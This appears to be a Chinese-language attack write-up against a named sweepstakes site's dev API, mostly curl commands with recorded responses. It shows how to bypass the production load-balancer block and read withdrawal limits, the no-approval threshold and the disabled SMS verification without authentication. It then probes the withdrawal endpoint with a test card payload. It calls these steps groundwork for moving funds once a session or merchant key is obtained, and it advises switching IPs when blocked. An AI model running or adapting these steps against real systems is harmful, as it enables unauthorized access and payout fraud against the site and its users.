# 未授权读取玩家端运营配置 / 还原出金链路入口
# 形态：生产入口 api.<主域> 由 AWS ALB 用固定 403 规则拦截；dev 后端 dev-api.<主域> 直接公网可达（Express）
# 时间：2026-11-07 13:22 (UTC+8) 首测；2026-11-07 05:24 UTC 复核

## 前置条件
# - dev-api.<主域> 可公网解析（本靶 98.86.212.145 / 52.205.103.101）
# - 无需账号 / Cookie / Token / 签名；直接 https 443

## ① 未授权读运营配置（主判据）
curl -sS --noproxy '*' -w "\nHTTP %{http_code} %{size_download}B\n" \
  "https://dev-api.prizeriot.com/api/v1/settings"

# 实测回显 HTTP/2 200，application/json，data.settings[] 全部键：
# FAUCET                          = {"GC":"10000","SC":1,"interval":1,"threshold":"24000"}
# GLOBAL_DAILY_WITHDRAWAL_ALLOWED = 1000
# KILL_SWITCH                     = {"enabled":false,"message":"Site is under maintenance"}
# POSTAL_CODE                     = {"gcMax":10000,"gcMin":10000,"scMax":3,"scMin":3,"interval":60,"postalCodeValidTill":30}
# REDEEMABLE_CATEGORIES           = [6,29,21]
# SITE_INFORMATION                = {siteName, supportEmail, S3 资源路径 ...}
# SMS_VERIFICATION                = {"enabled":false}
# SOCIAL_MEDIA_LINKS              = {...}
# WITHDRAWAL_LIMITS               = {"minAmount":30,"sameCardMaxbalance":200,
#                                    "maxAmountWithoutRequest":50,"sameCardWithdrawalLimit":100}
# 出款链路取用点：
#   minAmount=单笔最低 30；sameCardWithdrawalLimit=单卡累计 100；sameCardMaxbalance=单卡余额上限 200
#   maxAmountWithoutRequest=50（<=50 免人工审批）；GLOBAL_DAILY_WITHDRAWAL_ALLOWED=1000（全局日闸）
#   KILL_SWITCH.enabled=false（出款未关闭）；SMS_VERIFICATION.enabled=false（提现不强制短信）

## ② 对照：生产入口被 ALB 拦（证明"绕过"成立，避免误判）
curl -sS --noproxy '*' -o /dev/null -D - "https://api.prizeriot.com/api/v1/settings"
# HTTP/2 403
# server: awselb/2.0
# content-type: text/html  content-length: 118
# 对照一致才说明：不是接口关了，而是生产前置拦了；dev 后端本身没鉴权

## ③ 出金链路探针：参数校验先于会话鉴权
# 3a 空 body（无副作用，只触发校验错误）
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  "https://dev-api.prizeriot.com/api/v1/payment/fyntek/withdraw"
# HTTP 400
# {"data":{},"errors":{"statusCode":400,"error":"RequestValidationError","code":1002,
#  "explanation":{"body":["data must have required property 'amount'",
#                          "data must have required property 'paymentMethod'"]}}}
# => 路由存在、未授权可达、必填字段为 amount + paymentMethod

# 3b 补全 body（仍无副作用：被会话闸门挡在业务逻辑之前）
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"amount":30,"paymentMethod":"BASIC_CARD","card":{"cardNumber":"4111111111111111","cardholderName":"TEST USER","cardSecurityCode":"123","expiryMonth":"12","expiryYear":"2030"}}' \
  "https://dev-api.prizeriot.com/api/v1/payment/fyntek/withdraw"
# HTTP 401
# {"data":{},"errors":{"statusCode":401,"error":"InvalidToken","code":3025,
#  "message":"Your session has expired, please log in again"}}
# => 1002→3025 的顺序证明：请求体校验(1002) 先于身份校验(3025)；
#    客户端侧无签名/无 HMAC，纯 Cookie 会话鉴权 —— 拿到任一有效会话即可直接构造代付/提现

## ④ 同后端横向：其他未授权可达路由
curl -sS --noproxy '*' -w "\nHTTP %{http_code}\n" "https://dev-api.prizeriot.com/api/v1/kyc"
# HTTP 200  {"data":null,"errors":[]}   （路由存在，匿名可达，未登录返回空数据）

## 失败常见原因
# - dev-api 子域 NXDOMAIN / 404：该目标没有独立 dev 后端，只打生产
# - dev 也回 401 InvalidToken code=3025：已修复（鉴权前置到了路由/中间件层）
# - 200 但返回 HTML 大页面：打到了前端 SPA 兜底，确认 /api/v1 的实际挂载前缀
# - 全线 403 且 server 非 awselb：出口 IP 被 CDN/WAF 拉黑，换出口再试
# - 若生产 api.<主域> 也返回 200 settings：说明 ALB 规则已改，本条"绕过 ALB"的定性需修正为纯未授权访问（漏洞仍然成立）

## 定级与边界
# 单条 settings 泄露属 info-leak（medium）；价值在于它是出金链路的参数底稿：
# 已知限额/免审批阈值/总闸状态/SMS 是否强制后，下一步才是补凭证（会话或商户密钥）走到账。
# 本条未取得任何凭据，也未实际下发资金 —— 只还原了链路与风控阈值。
